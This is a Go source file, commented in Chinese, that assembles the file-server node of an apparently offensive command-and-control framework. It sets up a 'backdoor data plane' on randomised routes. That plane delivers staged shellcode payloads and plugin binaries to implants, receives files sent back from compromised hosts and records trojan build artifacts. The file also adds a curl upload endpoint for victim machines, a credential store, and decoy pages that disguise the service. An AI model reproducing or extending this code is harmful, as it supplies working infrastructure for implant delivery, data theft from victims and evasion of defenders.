// Package fileworker 装配文件管理 worker：
// 操作员接口（蓝色直连）+ 后门数据面（一次性 token 直传）+ FileWorkerService gRPC。
package fileworker

import (
	"fmt"
	"log"
	"net"
	"os"
	"os/signal"
	"syscall"
	"time"

	"github.com/gin-gonic/gin"

	"xuantong/internal/fileworker/api"
	"xuantong/internal/fileworker/beaconapi"
	"xuantong/internal/fileworker/credential"
	"xuantong/internal/fileworker/curlapi"
	"xuantong/internal/fileworker/localcfg"
	"xuantong/internal/fileworker/meta"
	"xuantong/internal/fileworker/rpcserver"
	"xuantong/internal/fileworker/storage"
	"xuantong/internal/fileworker/storage/local"
	"xuantong/internal/fileworker/tempgc"
	"xuantong/internal/fileworker/transfer"
	"xuantong/pkg/controlgin"
	"xuantong/pkg/httplimit"
	"xuantong/pkg/model"
	xtversion "xuantong/pkg/version"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/workersdk"
)

// Version 是 fileworker 版本号（与发布包、SDK、控制台统一）。
const Version = xtversion.Version

// Spec 是本 worker 实现的规范标识（随 GetStatus 上报，master 落台账展示）。
//
// 文件节点只有一个规范版本：对象存储、元数据、三类直传凭据与平台级凭据本
// 都在同一套 FileWorkerService 里，新增的都是可选方法（旧实现回 UNIMPLEMENTED，
// master 按自述能力清单降级）。因此标识恒为 v1——能力差异由 `features` 与
// `capability_json` 承载，不用规范标识区分。
const Spec = rpcserver.Spec

// Options 是启动 fileworker 所需的参数。
type Options struct {
	Local *localcfg.Config // 本地配置（fileworker.json）
	Debug bool

	// ConfigPath 是本地配置文件路径（key.txt 与它同目录）；
	// 为空时按当前工作目录推导。
	ConfigPath string
}

// Run 启动 fileworker，阻塞直到收到退出信号。
func Run(opts Options) error {
	cfg := opts.Local

	st, err := newStorage(cfg.Storage)
	if err != nil {
		return err
	}

	// 自有元数据库
	if _, err := model.Connect(cfg.DB, opts.Debug); err != nil {
		return fmt.Errorf("打开节点库失败：%w", err)
	}
	// WAL 定期 checkpoint：回收 -wal 日志文件，避免写入多的库日志无限增长。
	defer model.StartCheckpointLoop(model.DB)()
	if err := model.AutoMigrate(model.DB, model.ResourceModels()...); err != nil {
		return fmt.Errorf("迁移节点库失败：%w", err)
	}

	// 临时访问凭据表（文件节点铸造，数据面校验）
	transfers := transfer.NewManager(time.Duration(cfg.TransferTTL) * time.Second)
	transfers.SetLimit(cfg.CredentialLimit)

	// 中转分区兜底清扫：中转对象正常由数据面「取走后删除」，但注入编排中途
	// 失败（确认/铸凭据/下发失败、master 在推送后崩溃）时没有第二个删除者，
	// temp 桶又不登记元数据，操作员在控制台看不到也删不掉。按保留期回收，
	// 避免几十 MB 的载荷永久占着节点磁盘。
	tempgc.Start(st, time.Duration(cfg.TempGCSeconds)*time.Second, func(msg string) {
		model.SystemLog("/fileworker/gc", msg)
	})

	// 数据面：反序列化回调把收到的文件登记进 file_sync
	beacon := beaconapi.NewHandler(st, transfers)
	beacon.Logf = func(path, msg string) { model.SystemLog(path, msg) }
	// 数据面登记回调：按凭据绑定的元数据类别落库。
	// 被控端回传落回传文件元数据，产物推送落后门产物元数据。
	beacon.Uploaded = func(info beaconapi.UploadInfo) {
		// 注入分发物落地即核算：中转分区里的分发物合计超上限时，从最老的开始
		// 淘汰（新的覆盖最老的）。周期清扫是兜底，这里是即时的那一道。
		if info.Bucket == storage.BucketTemp && storage.IsDispatchKey(info.Key) {
			evicted, err := tempgc.EnforceCapacity(st)
			if err != nil {
				model.SystemLog("/fileworker/upload", "核算注入分发物容量失败！"+err.Error())
			}
			for _, o := range evicted {
				model.SystemLog("/fileworker/upload", fmt.Sprintf("容量淘汰注入分发物 %s（%d 字节，最后修改 %s），上限 %d 字节",
					o.Key, o.Size, o.ModTime.Format("2006-01-02 15:04:05"), tempgc.DispatchMaxBytes))
			}
		}
		switch info.Kind {
		case pb.FileMetaKind_FILE_META_TROJAN:
			user, typ, salt := meta.SplitTrojanExtra(info.Extra)
			if err := meta.AddTrojan(info.Key, info.Filename, info.SizeText, user, typ, salt); err != nil {
				model.SystemLog("/fileworker/upload", "登记产物元数据失败！"+err.Error())
			}
		case pb.FileMetaKind_FILE_META_SYNC:
			if err := meta.AddSyncFile(info.Filename, info.Key, info.SizeText); err != nil {
				model.SystemLog("/fileworker/upload", "登记回传文件失败！"+err.Error())
			}
		}
	}

	// 临时上传端点（数据面）：面向「只有 curl 的目标机」，文件落回传分区。
	// 路径段独立于后门路由（cfg.CurlRoute），不会出现在任何后门产物里。
	curl := curlapi.NewHandler(st, transfers, cfg.CurlMaxBytes)
	curl.Logf = func(path, msg string) { model.SystemLog(path, msg) }
	curl.Uploaded = func(filename, key, sizeText string) {
		if err := meta.AddSyncFile(filename, key, sizeText); err != nil {
			model.SystemLog("/fileworker/curl", "登记回传文件失败！"+err.Error())
		}
	}

	// 操作员直连面：浏览器凭 GrantOperatorAccess 铸发的短 TTL token 收发文件字节流
	operator := api.NewHandler(st, transfers)

	// 凭据本（平台级凭据资产层）：密文落 cred 分区对象 + file_cred 元数据行。
	// 加密密钥来自 keys.cred_secret（正常启动时生成，绝不轮换）。
	if created, err := cfg.EnsureCredSecret(); err != nil {
		return fmt.Errorf("生成凭据本密钥失败：%w", err)
	} else if created {
		if err := cfg.Save(opts.ConfigPath); err != nil {
			return fmt.Errorf("写回凭据本密钥失败：%w", err)
		}
	}
	credSecret, err := cfg.CredSecretBytes()
	if err != nil {
		return fmt.Errorf("凭据本密钥不可用：%w", err)
	}
	credStore, err := credential.New(model.DB, st, credSecret, func(path, msg string) {
		model.SystemLog(path, msg)
	})
	if err != nil {
		return fmt.Errorf("初始化凭据本失败：%w", err)
	}

	// gRPC 服务端对象（装配 rpcserver 与状态）
	rpcSrv := rpcserver.New(st)
	rpcSrv.Name = cfg.Name
	rpcSrv.Version = Version
	rpcSrv.Started = time.Now()
	rpcSrv.Transfers = transfers
	rpcSrv.APIAddr = cfg.APIDialAddr()
	rpcSrv.PublicAddr = cfg.PublicAddrBeacon
	rpcSrv.PublicAddrAPI = cfg.PublicAddrAPI
	rpcSrv.Routes = cfg.Routes
	rpcSrv.CurlRoute = cfg.CurlRoute
	rpcSrv.CurlKeyTTL = cfg.CurlKeyTTL
	rpcSrv.Creds = credStore

	// 先建立 gRPC 监听，确认端口可用后再打印接入密钥：密钥必须在服务可用后才输出。
	lis, err := net.Listen("tcp", cfg.RPCListen)
	if err != nil {
		return fmt.Errorf("监听 gRPC 失败：%w", err)
	}

	// 两个 HTTP 服务 + 一个 gRPC 服务并行
	errCh := make(chan error, 3)
	go func() { errCh <- runBeacon(beacon, curl, opts) }()
	go func() { errCh <- runOperator(operator, opts) }()
	go func() { errCh <- runRPC(rpcSrv, opts, lis) }()

	model.SystemLog("fileworker 启动", "节点 "+cfg.Name)
	log.Printf("fileworker %s 已启动（操作员 %s / 数据面 %s / gRPC %s）",
		cfg.Name, cfg.ListenAPI, cfg.ListenBeacon, cfg.RPCListen)
	workersdk.PrintAccessKeyFor(opts.ConfigPath, cfg.Keys.AccessKey)
	log.Printf("请在 master 前端“节点管理”添加节点：IP 填本机可达地址，端口填 %s，密钥填上面的 16 位串",
		gRPCPort(cfg.RPCListen))

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	select {
	case err := <-errCh:
		return err
	case s := <-sig:
		log.Println("收到退出信号，fileworker 停止：", s)
		return nil
	}
}

// newStorage 按配置创建存储驱动。
func newStorage(cfg localcfg.Storage) (storage.Driver, error) {
	switch cfg.Driver {
	case "local", "":
		return local.NewLocal(cfg.Local.Root)
	case "oss":
		return nil, fmt.Errorf("oss 驱动尚未实现（预留接口，见 internal/fileworker/storage/oss）")
	default:
		return nil, fmt.Errorf("未知的存储驱动：%s", cfg.Driver)
	}
}

// newBeaconRouter 装配后门数据面路由。
//
// 单独抽出来便于回归测试直接检查路由表：数据面只允许出现路由数组里的随机路由，
// 任何固定路径的载荷下载入口（例如曾经的 /api/v1/getcode）都不得再挂回来。
func newBeaconRouter(h *beaconapi.Handler, curl *curlapi.Handler, local *localcfg.Config) *gin.Engine {
	app := controlgin.New()
	r := local.Routes

	// 后门侧与 C stager 都把数据面地址拼成 <节点地址>/api/v1<RAPI[i]>（与旧协议一致），
	// 所以这里必须挂在 /api/v1 下。
	//
	// 数据面只挂路由数组里的随机路由，不再挂任何固定路径：此前为旧 stager 保留的
	// 固定免凭据端点 /api/v1/getcode 会向任意请求方交出 shellcode 常驻载荷（内含
	// 握手材料），已删除；C stager 一律走 RAPI[5] 分段拉取（StagePull）。
	v1 := app.Group("/api/v1")
	v1.GET(r[routes.IdxPull], h.WSPull)           // 拉取对象（凭据握手 + 会话密钥）
	v1.GET(r[routes.IdxPluginPull], h.PluginDown) // 拉取插件二进制（同上）
	v1.GET(r[routes.IdxPush], h.WSPush)           // 推送回传文件（同上）
	v1.POST(r[routes.IdxHTTPPull], h.HttpPull)    // HTTP 兜底：拉取
	v1.POST(r[routes.IdxHTTPPush], h.HttpPush)    // HTTP 兜底：推送
	v1.GET(r[routes.IdxStage], h.StagePull)       // stage 分段拉取（C stager，CRC32 校验和链）

	// 临时上传端点：面向「只有 curl 的目标机」。路径段独立于后门路由，
	// 不占用 routes[] 的任何一个下标，也不出现在任何后门产物里。
	// 命中以外的路径仍由 ControlGin 的 NoRoute 伪装页兜底。
	//
	// 用 Any 注册全部方法：路径写对但方法用错时由 handler 回结构化 405，
	// 而不是落到伪装页——目标机上需要能分辨「地址错了」与「方法错了」。
	curlPath := "/curl/" + local.CurlRoute
	v1.Any(curlPath, curl.Upload)
	return app
}

// runBeacon 启动后门数据面。
func runBeacon(h *beaconapi.Handler, curl *curlapi.Handler, opts Options) error {
	app := newBeaconRouter(h, curl, opts.Local)
	log.Println("后门数据面监听：", opts.Local.ListenBeacon)
	return workersdk.ServeHTTP(opts.Local.ListenBeacon, app, workersdk.TransferTimeout)
}

// newOperatorRouter 装配操作员直连面的路由。
//
// 只有一条端点 /api/v1/object：GET 下载（带 Range 时回 206 支持断点续传）、
// HEAD 只读查询、POST 分片上传。元数据与业务语义全部在 gRPC
// （FileWorkerService），本面不再有路径契约。
func newOperatorRouter(h *api.Handler) *gin.Engine {
	app := controlgin.New()

	v1 := app.Group("/api/v1")
	v1.GET("/object", h.ObjectGet) // 下载（凭据走 X-VB-Cred 请求头）
	// HEAD：只读查询。下载方向回大小与 ETag，上传方向回已收字节数——
	// 客户端断线后据此与服务端对齐真值再续传。
	v1.HEAD("/object", h.ObjectHead)
	// 上传面限请求体体积：此前无上限，持 file:op 凭据者可把节点磁盘写满。
	v1.POST("/object", httplimit.LimitBody(api.MaxUploadBytes), h.ObjectPost)

	return app
}

// runOperator 启动操作员直连面：唯一端点 /api/v1/object，凭临时访问凭证收发字节流。
func runOperator(h *api.Handler, opts Options) error {
	app := newOperatorRouter(h)

	log.Println("操作员直连面监听：", opts.Local.ListenAPI)
	return workersdk.ServeHTTP(opts.Local.ListenAPI, app, workersdk.TransferTimeout)
}

// runRPC 启动 FileWorkerService gRPC 服务（监听器已在 Run 中建好）。
// 单令牌：只认本节点的 16 位接入密钥（master 调用时携带）。
func runRPC(s *rpcserver.Server, opts Options, lis net.Listener) error {
	srv := workersdk.NewWorkerRPCServer(opts.Local.Keys.AccessKey)
	pb.RegisterFileWorkerServiceServer(srv, s)
	return srv.Serve(lis)
}

// gRPCPort 从监听地址中取出端口，供“前端添加节点”提示使用。
func gRPCPort(listen string) string {
	if _, port, err := net.SplitHostPort(listen); err == nil {
		return port
	}
	return listen
}
